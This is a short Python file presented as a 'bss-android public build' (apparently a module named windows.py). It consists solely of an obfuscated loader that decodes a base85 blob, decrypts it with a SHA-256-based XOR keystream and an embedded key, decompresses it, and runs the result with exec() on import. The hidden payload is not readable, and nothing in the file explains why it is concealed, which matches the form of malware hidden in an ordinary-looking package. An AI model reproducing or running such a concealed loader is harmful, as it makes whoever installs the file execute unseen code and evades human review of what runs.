# bss-android public build
import base64 as _b, hashlib as _h, zlib as _z
def _l(_p, _k):
    _d, _key = _b.b85decode(_p), _b.b85decode(_k)
    _o, _s, _i = bytearray(len(_d)), _h.sha256(_key).digest(), 0
    while _i < len(_d):
        for _j, _v in enumerate(_d[_i:_i + 32]):
            _o[_i + _j] = _v ^ _s[_j]
        _s = _h.sha256(_s + _key).digest()
        _i += 32
    return _z.decompress(_o).decode('utf-8')
exec(compile(_l('7gsuunu+!^YElv>$B_W>4mG0u3SpwK<1eUHM&WojfXUL}Y728lQvx$al)AobzdO&#!JoJmHSQF%07Y5eO{BG+zhhNkK+w%*U~VmfBXw-^Is<WLQijD39C|Yw9r7<Q!^&s+t#O~48>gd&FwC1-%%L~0$ZL*d0*v!OQf3Oa&kQFrvC`&#tS74YfyYBE)(ns!8)Rmi&4>`ME1{^kBl$y~!GMb_<hYctoD=JV6Dq!RzB!<){Y$YMTNFwtgO-r*HV}Eetk{c#AS2(X!mienxDcrJ*(cq*pDab0Keu0GRExm_1<w6n+pQ<9aA$u~vFHLFVzTG~$}2NC%zP+n<fw<#_zp#k@qF2jS-3FK_|aC_ST>znPg%ZhWij)x2x8a?rlKW~z?1uGqmE)UqpBu87`mdCMOHf7={8dM8&|Ect9*keOdW9};<O|e=Xe(0{Wm1+Ya<zcxdSG~SNYbp6N1j{(2n=7MGkXL%9sFAT(wVqTq2?Bj>>)l1GK=>ma2nnf}(!{$nS2aQ)Pu_NdRS4zo72*#g(dAPw>39ji11|cXpP;ItIc0?^2&*IhvEoA1X5b|0HhlADTxYS7UEuUpuT7R)%qV5l8tRH@4?kW|o{cgC<hIsd+rh15tLi<zf!K=fnF&pVsSzkJg8oFZ4-Sev42xxnM*;RU>$IJb{7%O5;K$SCg!p8{Ri3;0*&@+iPvsswTq`qN3esglH4cEq~V!iNCX$XXM|H6lHK<pEy_Ors}gzoFnZ!hAQN`ceuvTYDv@Aj%)ml)CXG9DBO@PCqXsT!2xXlTTd;)6Iq=NUJS<JSQt~GjQL9zyq1(B3Q=Je?jRnrjH47Kn1k^8m{s?bfaQ(a{#W%ut;^>Z>u}K>jCqTwCq(@RED14XlwS<08hVChOSDMN?jAV+8A-n1cxWBJZ;2T6Gr)1lD%t@yAx<`Eli$6XTlF!ROt-zal@w+BUJ2~um`>81adVb84z8~M9R<vpmS#bsN8jJWvukGViDiM_D-YLL>R|~n*ujKb5<ea_=~{~hHDtX^y1{lX$vl2|O5091TBm8Crff!6DG)|JNUdakr8=O|6Ne47n$}R<TfqPyb-8xXQUN_{o)Tj{W8Q;?oj={2zFQYIb)MnWz(6owhQv$qSl=*;(!RafPgHUI=!zOAfpe};*`XbD3+_;L1GFIZUf78AJ(kq>;bwpDyGCpNsJ<=vm7^*`%;_kSv5UaR#8wo}-}dYNT)vAA{E{hKt&9$#t4mu(<@^=syn&Sg5gTDI{UNkVSNvcIHR=8Z0f)KPuNSM=w}-929pw{gkIJ%e<p', 'k^DgQK8W$BglQu>D84#{1SAF%p^Qyl'), globals().get('__file__', '<bss_android/windows.py>'), 'exec'), globals())
